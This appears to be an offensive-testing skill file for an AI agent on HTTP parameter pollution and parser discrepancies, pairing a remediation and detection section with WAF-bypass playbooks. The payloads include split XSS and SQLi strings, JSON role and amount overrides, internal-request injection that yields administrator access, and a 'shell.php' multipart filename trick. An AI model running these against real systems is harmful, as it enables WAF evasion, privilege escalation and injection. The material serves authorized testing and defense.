---
name: godmode-parameter-pollution
description: "HTTP Parameter Pollution (HPP) and parameter/parser-discrepancy abuse for authorized web testing: exploit server-specific handling of duplicate query/body parameters (first-wins, last-wins, comma-join, array), ASP.NET comma-concatenation to split payloads past a WAF, JSON duplicate-key and array/type-confusion pollution, multipart boundary discrepancies (WAFFLED), and parameter cloaking for cache/auth/logic bypass. Covers per-framework parsing tables, WAF evasion by splitting a signature across polluted params, and tooling (Param Miner, bypass-level counts). Load when a request has duplicable parameters, when a WAF blocks a clean payload, when front-end and back-end may parse params differently, or when testing auth/logic that trusts a single parameter value. Companion arsenal.md (per-stack pollution set) and bypasses.md (parser-differential tree)."
version: "1.2.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API parameter parsing"
severity: high
difficulty: intermediate
triggers:
  - "parameter pollution"
  - "hpp"
  - "server-side parameter pollution"
  - "sspp"
  - "http parameter pollution"
  - "duplicate parameters"
  - "json duplicate keys"
  - "parameter cloaking"
  - "waf bypass parameter"
  - "parser discrepancy"
tags:
  - parameter-pollution
  - hpp
  - waf-bypass
  - parser-differential
  - web
mitre:
  - T1190
cwe:
  - CWE-235
  - CWE-436
  - CWE-20
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-04"
capec:
  - CAPEC-460
tools:
  - burp-suite
  - param-miner
  - ffuf
  - curl
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-waf-bypass
  - godmode-web-cache-poisoning
  - godmode-sqli
  - godmode-xss
  - godmode-oauth
  - godmode-file-upload
authorization: required
sources:
  - title: "OWASP WSTG — Testing for HTTP Parameter Pollution (WSTG-INPV-04)"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection_Testing/04-Testing_for_HTTP_Parameter_Pollution"
    kind: standard
  - title: "Ethiack (Bruno Mendes) — Bypassing WAFs for fun and JS injection with parameter pollution"
    url: "https://ethiack.com/info-hub/research/bypassing-wafs-for-fun-and-js-injection-with-parameter-pollution"
    date: "2025-08-04"
    kind: research
  - title: "WAFFLED: Exploiting Parsing Discrepancies to Bypass Web Application Firewalls (arXiv:2503.10846)"
    url: "https://arxiv.org/abs/2503.10846"
    date: "2025-03"
    kind: research
  - title: "Luca Carettoni & Stefano Di Paola — HTTP Parameter Pollution (OWASP AppSec EU 2009)"
    url: "https://www.slideshare.net/slideshow/appsec-eu09-carettonidipaolav08/40073010"
    date: "2009-05"
    kind: talk
  - title: "PortSwigger Web Security Academy — Server-side parameter pollution"
    url: "https://portswigger.net/web-security/api-testing/server-side-parameter-pollution"
    date: "2026-12"
    kind: docs
  - title: "Trail of Bits — Unexpected security footguns in Go's parsers"
    url: "https://blog.trailofbits.com/2025/06/17/unexpected-security-footguns-in-gos-parsers/"
    date: "2025-06-17"
    kind: research
  - title: "Bishop Fox — An Exploration of JSON Interoperability Vulnerabilities"
    url: "https://bishopfox.com/blog/json-interoperability-vulnerabilities"
    date: "2021-02"
    kind: research
  - title: "Hacktron — React2Shell Vercel WAF bypass (multipart parser differentials)"
    url: "https://www.hacktron.ai/blog/react2shell-vercel-waf-bypass"
    date: "2026-05-04"
    kind: research
  - title: "joernchen — Parser Differentials: When Interpretation Becomes a Vulnerability (OffensiveCon 2025)"
    url: "https://www.offensivecon.org/speakers/2025/joernchen.html"
    date: "2025-05"
    kind: talk
  - title: "CVE record — CVE-2026-44974 (@hapi/content duplicate header parameters)"
    url: "https://www.cve.org/CVERecord?id=CVE-2026-44974"
    date: "2026-07-17"
    kind: cve
  - title: "CVE record — CVE-2017-12635 (CouchDB duplicate JSON key privilege escalation)"
    url: "https://www.cve.org/CVERecord?id=CVE-2017-12635"
    date: "2017-11-14"
    kind: cve
  - title: "Acunetix — What is HTTP parameter pollution (HPP)?"
    url: "https://www.acunetix.com/blog/whitepaper-http-parameter-pollution/"
    kind: blog
  - title: "Imperva — HTTP Parameter Pollution"
    url: "https://www.imperva.com/learn/application-security/http-parameter-pollution/"
    kind: docs
  - title: "PayloadsAllTheThings — HTTP Parameter Pollution"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/HTTP%20Parameter%20Pollution"
    kind: research
---

# HTTP Parameter Pollution & Parser Discrepancy — Offensive Testing Methodology

HPP sends the *same* parameter more than once (or in a conflicting location) and exploits the fact that frameworks disagree on which value to use. The front-end WAF might read the first value, the back-end the last — or ASP.NET might helpfully *concatenate* them with commas, letting you reassemble a payload the WAF never saw whole. Modern HPP is really about **parser discrepancies**: query vs body, duplicate JSON keys, array/type confusion, and multipart boundary parsing — any seam where two components read the same input differently.

> **Authorization:** Parameter pollution is used to bypass access control and WAFs and to feed other injections — exploit only within a written scope, and keep the delivered payload benign (a proof marker, not a destructive action). See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map parameters** (query, body, JSON, multipart, headers) and find ones that influence auth, logic, or are reflected.
2. **Fingerprint the stack** (server header, framework tells) to predict duplicate-handling behaviour.
3. **Pollute**: send the parameter twice with different values and observe which one the app uses.
4. **Hunt for a discrepancy**: does the WAF/front-end pick a different value than the back-end? Does query override body (or vice versa)?
5. **Weaponize**: split a blocked signature across duplicates (WAF bypass), cloak a parameter to poison cache/logic, or override a trusted value.
6. **Prove impact** with the minimal benign PoC and recommend canonicalization.

---

## Reconnaissance & Surface Mapping

```bash
# Fingerprint the server/framework — duplicate handling is per-stack.
curl -sI https://target.example/ | grep -iE 'server|x-powered-by|x-aspnet-version'
# Baseline a parameter's behaviour, then pollute it.
curl -s 'https://target.example/search?q=hello'
curl -s 'https://target.example/search?q=hello&q=world'   # which value wins?
```

### Per-framework duplicate-parameter handling (predict before you test)

| Technology / parser | `?p=a&p=b` resolves to | Notes |
|---|---|---|
| ASP.NET / IIS (`HttpUtility.ParseQueryString`) | `a,b` (comma-joined) | **Enables payload-splitting** across duplicates |
| PHP / Apache | `b` (last wins) | earlier values discarded |
| JSP / Tomcat, Spring `getParameter()` | `a` (first wins) | `getParameterValues()` sees both |
| Python (Flask `request.args.get`) | `a` (first) | `getlist()` sees both |
| Python (Django `GET[...]`) | `b` (last) | `getlist()` sees both |
| Node.js / Express (`qs`) | `['a','b']` (array) | array/type confusion; an array concatenated into a string becomes `a,b`, so splitting works on Node sinks too. Express 5 defaults to the "simple" query parser (no nested `p[x]` objects) |
| Spring MVC `@RequestParam String p` | `a,b` (reported comma-join) | community-reported; verify per target |
| FastAPI / Starlette `query_params["p"]` | `b` (last) | `getlist()` sees both (Starlette source) |
| Go `net/http` `r.FormValue`, Gin `c.Query` | `a` (first) | `r.Form[...]` / `QueryArray` see both (Gin source) |
| Ruby on Rails / Rack | `b` (last) | `;` separator only on Rack 2.x (`/[&;] */`); Rack 3 splits on `&` only |
| Python stdlib `parse_qs` | list | `;` split only before 3.9.2 / 3.8.8 / 3.7.10 / 3.6.13 (CVE-2021-23336) |

ASP.NET, PHP, JSP/Tomcat and Perl rows match the original Carettoni/Di Paola (OWASP AppSec EU 2009) table; Flask, Django, Express, Go and Rails rows follow each framework's documented accessor. Values drift across versions — **verify empirically**, use the table only to prioritize.

---

## Detection & Triage

```
# Decision tree
?p=a&p=b -> app shows "a" ............. first-wins (JSP/Flask/Go/first-param)
?p=a&p=b -> app shows "b" ............. last-wins  (PHP/Django/Rails)
?p=a&p=b -> app shows "a,b" .......... comma-join (ASP.NET) -> payload splitting available
?p=a&p=b -> app shows ["a","b"] ...... array (Express/qs) -> array/type confusion
WAF blocks ?p=<payload> but allows split across ?p=..&p=..  -> WAF/back-end differential
query value overrides body (or vice versa)  -> location discrepancy (auth/logic bypass)
```

The money question: **does the WAF evaluate a different value than the application?** Put a clearly-malicious token in one copy and the real payload in another and see which gets blocked vs which executes.

---

## Exploitation

### ASP.NET comma-concatenation — split a payload past the WAF (Ethiack, 2025-08-04)

`HttpUtility.ParseQueryString()` joins duplicate query params with commas, and JavaScript treats comma-separated expressions as valid code. A WAF inspecting each parameter in isolation never sees the whole signature:

```text
# Each fragment alone looks benign; ASP.NET rebuilds -> 1',alert(document.domain),'2
?q=1'&q=alert(document.domain)&q='2
# Reflected into a JS string/attribute context, the commas chain the expressions.
```

Ethiack's published payloads (JS string context, 17 WAF configurations):

```text
q=';alert(1),'                                                   # plain: passed 17.6%
q=1'+1;let+asd=window&q=def='al'+'ert'+;asd[def](1&q=2);'        # semicolon split
q=1'%0aasd=window&q=def="al"+"ert"&q=asd[def](1)+'               # line-break split: passed 70.6%
```

Applies where duplicates become `a,b`: ASP.NET and classic ASP, and Node sinks that concatenate `req.query.q`
(an array stringifies to `a,b`). Inert where the sink keeps an array (Go `r.URL.Query()`, Zope lists).

### Server-side parameter pollution (SSPP): your input lands in an internal request

Front ends and BFF layers often build a second, internal API request from your input without encoding it. Then an
encoded `&`, `#` or `/` in your value becomes structure in the internal request (PortSwigger Academy, SSPP):

```text
GET /userSearch?name=peter%23foo&back=/home              # %23 truncates server-appended params (e.g. &publicProfile=true)
GET /userSearch?name=peter%26foo=xyz&back=/home          # unknown param injected: response unchanged = injected but ignored
GET /userSearch?name=peter%26email=foo&back=/home        # known param injected (names from JS, docs, Param Miner)
GET /userSearch?name=peter%26name=administrator          # override: which copy wins on the internal stack?
GET /edit_profile.php?name=peter%2f..%2fadmin            # REST path: internal call becomes /api/users/peter/../admin
POST /myaccount   name=peter","access_level":"administrator             # form value -> internal JSON body
POST /myaccount   {"name":"peter\",\"access_level\":\"administrator"}   # JSON value -> internal JSON body
```

Decision tree: the response changes only with the encoded `%26`/`%23`/`%2f` (not with the literal) → the value is
placed raw into an internal URL or body. Walk the REST path back to API docs (`../../openapi.json`). Fix: encode
values for the internal URL or body context, build internal requests with a URL/JSON library, never concatenation.

### Multipart and header-parameter duplicates

```text
Content-Type: multipart/form-data; boundary=y; boundary=x          # WAF and body parser pick different boundaries
Content-Disposition: form-data; name="file"; filename="safe.txt"; filename="shell.php"   # @hapi/content < 6.0.2 kept the last
                                                                                         # filename but the first charset/boundary (CVE-2026-44974)
```
Hacktron (2026-05-04) reported WAF bypasses from duplicate `boundary=`, duplicate per-part `Content-Type`/`charset`
(UTF-16LE bodies) and a fake terminator line before the real parts. Confirm which copy the back end reads with a
benign value first. Full multipart ladder: `godmode-waf-bypass` bypasses.md section 6.

### JSON interoperability and duplicate keys

```json
{"id":1,"qty":-1,"qty":1}               // validator reads one qty, processor the other (Bishop Fox)
{"role":"user","ROLE":"admin"}          // Go encoding/json matches keys case-insensitively, last wins (Trail of Bits 2025-06-17)
{"test":1,"test\ud800":2}               // key collision after invalid-surrogate truncation in some parsers
```
CouchDB CVE-2017-12635 is the reference case: Erlang and JavaScript JSON parsers disagreed on duplicate `roles` keys,
giving `_admin`.

### JSON pollution — duplicate keys & type confusion

Most JSON parsers accept duplicate keys but pick *different* ones (first vs last); a WAF and the app may disagree:

```json
{"role":"user","role":"admin"}
{"amount":1,"amount":1000000}
```

Type/array confusion where the app expects a scalar:

```json
{"username":"admin","username":["admin","x"]}
{"filter":"active"}  vs  {"filter":["active","' OR 1=1-- -"]}
```

### Multipart / content-type discrepancies (WAFFLED, 2025)

Front-end WAF and back-end disagree on multipart boundary parsing or `Content-Type` interpretation. WAFFLED (arXiv 2503.10846, ACSAC 2025) reported 1,207 bypasses across AWS, Azure, Cloud Armor, Cloudflare and ModSecurity, with multipart classes such as boundary manipulation, RFC 2231 boundary continuation, charset/Content-Type tweaks and line-ending changes; duplicate part names are a separate generic test, not one of its classes.

### Query-vs-body and location override

If the same name exists in both query string and body, servers differ on precedence. Use it to override a value the app trusts from one location but the WAF inspects in the other:

```http
POST /transfer?account=victim HTTP/1.1
Content-Type: application/x-www-form-urlencoded

account=attacker&amount=1
```

### Parameter cloaking (cache / Rails)

Hide a second parameter using a non-standard delimiter the cache/front-end ignores but the back-end parses (`;` in Rails/Rack, extra `&`). Pairs directly with `godmode-web-cache-poisoning` to slip an unkeyed/extra parameter into a cached response.

```text
GET /path?utm=1;malicious=payload   # cache keys on utm, back-end also parses malicious
```
Version caveats: Rack 3 and Python >= 3.9.2 no longer split on `;` by default; Rack < 2.2.18 also skipped the
parameter-count limit for `;`-separated params (CVE-2025-59830).

### Feeding other injections

HPP is a delivery mechanism: split SQLi / XSS / command payloads across duplicates to evade signatures, then let the vulnerable sink reassemble them (`godmode-sqli`, `godmode-xss`). The comma must land where the grammar tolerates it: `?id=1 UNION SELECT 1&id=2&id=name FROM sys.tables--` joins to `1 UNION SELECT 1,2,name FROM sys.tables--`; `?x=<script>/*&x=*/alert(1)/*&x=*/</script>` joins to `<script>/*,*/alert(1)/*,*/</script>`. Validated shapes are in [arsenal.md](arsenal.md) section 7.

---

## Payload Arsenal

Curated per-stack pollution set. The **full arsenal** — every framework's split/override syntax, the JSON duplicate-key/type-confusion catalogue, multipart-boundary smuggling variants (WAFFLED), cloaking delimiters per stack, and worked split-SQLi/split-XSS payloads — is in [`arsenal.md`](arsenal.md).

```text
# Resolve the stack's duplicate behavior first:
?p=a&p=b   ->  a        (first-wins: JSP/Tomcat, Spring getParameter, Flask .get, Go FormValue)
?p=a&p=b   ->  b        (last-wins:  PHP/Apache, Django GET[], Rails/Rack)
?p=a&p=b   ->  a,b      (comma-join: ASP.NET/IIS)  => payload SPLITTING available
?p=a&p=b   ->  [a,b]    (array:      Express/qs)    => array/type confusion

# ASP.NET comma-join JS-injection split (each fragment benign; ASP.NET rebuilds 1',alert(document.domain),'2):
?q=1'&q=alert(document.domain)&q='2

# JSON duplicate-key & type/array confusion (WAF and app may pick different keys):
{"role":"user","role":"admin"}            {"amount":1,"amount":1000000}
{"username":"admin","username":["admin","x"]}   {"filter":["active","' OR 1=1-- -"]}

# query-vs-body override (server trusts one location, WAF inspects the other):
POST /transfer?account=victim    body: account=attacker&amount=1

# parameter cloaking (delimiter the cache/front-end ignores, back-end parses):
/path?utm=1;malicious=payload            ?a=1&b=2%26c=3           ?p[]=admin
```

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-07 | **CVE-2026-44974** duplicate Content-Disposition/Content-Type parameters (`filename` last, `charset`/`boundary` first) | @hapi/content < 6.0.2 | Upload allow-list sees one filename, storage another — CVE record |
| 2026-05 | **Multipart duplicate `boundary=` / per-part charset differentials** | WAF in front of busboy | Hacktron 2026-05-04 |
| 2026-05 | **CVE-2026-44574** crafted query params alter the dynamic route value seen behind middleware | Next.js 15.4.0 to < 15.5.16, 16.0.0 to < 16.2.5 | Authorization bypass — CVE record |
| 2026-05 | **CVE-2026-9689** IdP appends `code`/`state` to a redirect URI that already holds them | Keycloak (Red Hat build 26.x) with broad redirect URIs | First-wins clients trust attacker values; pair with `godmode-oauth` — CVE record |
| 2025-12 | **CVE-2025-15284** `qs` `arrayLimit` not enforced for `a[]=` | qs < 6.14.1 (and older branches) | CVE record |
| 2025-09 | **CVE-2025-59830** `;`-separated params bypass Rack `params_limit` | Rack < 2.2.18 | CVE record |
| 2025-08 | **ASP.NET comma-join JS split** (17.6% plain vs 70.6% line-break split across 17 WAF configs) | ASP.NET, Node sinks behind WAFs | Ethiack 2025-08-04; Cloud Armor, Azure DRS 2.1 and open-appsec blocked all three payloads, AWS Managed Rules, Cyber Security Cloud and F5 rule sets let all three through |
| 2025-07 | **CVE-2025-54576** `skip_auth_routes` regex matched the query string | oauth2-proxy <= 7.10.0 | Params that echo an allow-listed path skip auth — CVE record |
| 2025-06 | **Go parser footguns**: case-insensitive JSON keys, last-wins duplicates, `json:"-,"` | Go back ends behind non-Go validators | Trail of Bits 2025-06-17 |
| 2025-03 | **WAFFLED** JSON / multipart / XML parser discrepancies | AWS, Azure, Cloud Armor, Cloudflare, ModSecurity | arXiv 2503.10846 |
| 2024-01 | **CVE-2024-0402** Ruby vs Go YAML key differential (GitLab workspaces file write) | GitLab 16.0 to < 16.6.6 / 16.7.4 / 16.8.1 | joernchen, parser differentials |
| 2021-02 | **CVE-2021-23336** `;` parameter cloaking in `parse_qs` | CPython < 3.9.2 / 3.8.8 / 3.7.10 / 3.6.13 | CVE record |
| 2017-11 | **CVE-2017-12635** duplicate JSON `roles` key, Erlang vs JS parser → `_admin` | CouchDB < 1.7.0, 2.x < 2.1.1 | Reference duplicate-key case — CVE record |

HPP itself is a technique, not a CVE; most catalogued CVEs are specific products inheriting a parser quirk — verify any CVE against its advisory. The 2025 research (Ethiack autonomous-hackbot run + WAFFLED academic study) confirms parser discrepancies now defeat major commercial WAFs at scale — fingerprint the specific WAF **and** back-end parser, because a split that beats one stack is inert on another.

---

## Bypass Playbook

This skill *is* a WAF-bypass primitive. The core idea: make the WAF and the application disagree about the request so the malicious value is only ever assembled *after* inspection. The **full tree** — every parser-differential class (query/body precedence, duplicate-param resolution, JSON key selection, multipart boundary, content-type confusion) mapped to the WAF+stack combo it defeats and the observable it leaves — is in [`bypasses.md`](bypasses.md).

```text
# Core differentials, from easiest to most exotic:
split across duplicates (ASP.NET comma-join)   ?q=1'&q=alert(document.domain)&q='2
first/last-wins WAF-vs-app mismatch            malicious in the copy the WAF ignores
query overrides body (or vice versa)           POST /x?p=clean  body: p=<payload>
JSON duplicate key (WAF reads first, app last) {"p":"clean","p":"<payload>"}
JSON scalar->array coercion                    {"p":["clean","<payload>"]}
multipart duplicate Content-Disposition name   two parts named "p"; WAF inspects one, app takes other
content-type confusion                         send JSON where WAF models form bodies, or vice versa
cloaking delimiter                             ?utm=1;p=<payload>  (Rails/Rack ';')
```

Combine with encoding/normalization and chunked tricks in `godmode-waf-bypass`, and with JSON-wrapping SQLi (`godmode-sqli`). Always fingerprint the specific WAF and back-end parser — pollution that bypasses one stack is inert on another.

---

## Proving Impact (Safe PoC)

- Deliver a **benign marker**: `alert(document.domain)` for reflected XSS via split, a read-only `version()` for a split SQLi, or showing a privileged value returned when you cloak `role`.
- Capture the exact request (both/all parameter copies), the WAF response to the *clean* payload (blocked), and the polluted request succeeding — that contrast is the finding.
- For auth/logic override, demonstrate the state the app used (e.g. it acted on `account=attacker`) without moving real value.
- Never ship a destructive payload "to be sure"; the split delivery is the point, not the damage.

## Detection / Defender View

- **In logs:** repeated identical parameter names in one request; query and body carrying the same name; JSON bodies with duplicate keys; requests with comma-joined values that reassemble to suspicious tokens; multipart requests with duplicate `Content-Disposition` names or odd boundaries.
- **Signatures/queries:** normalize before matching — count duplicate parameters/keys and alert on >1 for sensitive names (`role`, `amount`, `account`); flag divergence between WAF-parsed and app-parsed values if both are logged.
- **Hunt:** actions whose effective parameter value differs from what the edge logged; cache entries keyed on one value but serving another.

## Remediation

- **Canonicalize early and once:** reject duplicate parameters/keys outright, or define and enforce a single resolution rule (e.g. reject, don't silently join).
- **Reject duplicate JSON keys** at the parser (strict mode) and validate types (scalar where a scalar is expected).
- **Make the WAF and application parse identically** — same canonicalization, or a normalizing proxy in front that collapses duplicates before inspection.
- **Validate against a schema** (allowlist of parameter names/types/arity); treat unexpected arity as an error.
- **Don't trust a value from one location while validating another** — read security-relevant params from exactly one place.
- **Build internal requests with a URL/JSON library** and encode user values for that context (stops SSPP `%26`/`%23`/`%2f` and `","x":"` injection).
- **Multipart and header parameters:** reject duplicate `boundary`, `charset` and `filename` parameters; WAFs must fail closed on parse errors (Hacktron 2026).
- **Parsers:** Go `Decoder.DisallowUnknownFields()` and exact-case key checks; explicit `&` separator on Rack 2 / old Python; Express 5 simple query parser or qs `arrayLimit`; IdPs compare `redirect_uri` exactly and reject `code`/`state` inside it.

## Engagement Cheatsheet

```bash
# 1. fingerprint stack
curl -sI https://target.example/ | grep -iE 'server|x-powered-by|x-aspnet'
# 2. resolve duplicate behaviour
curl -s 'https://target.example/search?q=a&q=b'     # a | b | a,b | [a,b]
# 3. if comma-join (ASP.NET): split payload  ?q=1'&q=alert(document.domain)&q='2
# 4. JSON: {"role":"user","role":"admin"} ; array: {"x":["ok","payload"]}
# 5. find WAF/back-end differential: malicious in one copy, real payload in another
# 6. prove with benign marker, show clean-payload blocked vs polluted succeeds -> "canonicalize/reject dupes"
```

## Pitfalls & OPSEC

- Duplicate-handling is **version-specific** — always verify empirically rather than trusting the table.
- Splitting only works when the sink **reassembles** the fragments into one executable/parsable value (JS commas, SQL concat, comma-joined filter) — confirm the reflection/sink context first. Check the joined string yourself: `<svg,onload=...>` and `<img src=x,onerror=...>` do not execute.
- Some frameworks **reject** duplicate parameters entirely; that's a dead end, move on.
- Array/type confusion can crash the app (500s) — note it, but a crash isn't your goal; keep PoCs clean.
- Cloaking/pollution that works through a CDN may be stripped by an inner proxy — test the full chain.

## Key References

- CWE-235 (improper handling of extra params), CWE-436 (interpretation conflict), CWE-20 (improper input validation); OWASP A03:2021 / A05:2025; WSTG-INPV-04; CAPEC-460; ATT&CK T1190.
- OWASP WSTG — Testing for HTTP Parameter Pollution — https://owasp.org/www-project-web-security-testing-guide/
- Carettoni & Di Paola — HTTP Parameter Pollution (OWASP AppSec EU 2009) — https://www.slideshare.net/slideshow/appsec-eu09-carettonidipaolav08/40073010
- Ethiack — Bypassing WAFs with parameter pollution (2025-08-04) — https://ethiack.com/info-hub/research/bypassing-wafs-for-fun-and-js-injection-with-parameter-pollution
- WAFFLED — parsing-discrepancy WAF bypasses (arXiv:2503.10846, 2025) — https://arxiv.org/abs/2503.10846
- Acunetix — HTTP Parameter Pollution — https://www.acunetix.com/blog/whitepaper-http-parameter-pollution/
- PayloadsAllTheThings — HPP — https://github.com/swisskyrepo/PayloadsAllTheThings
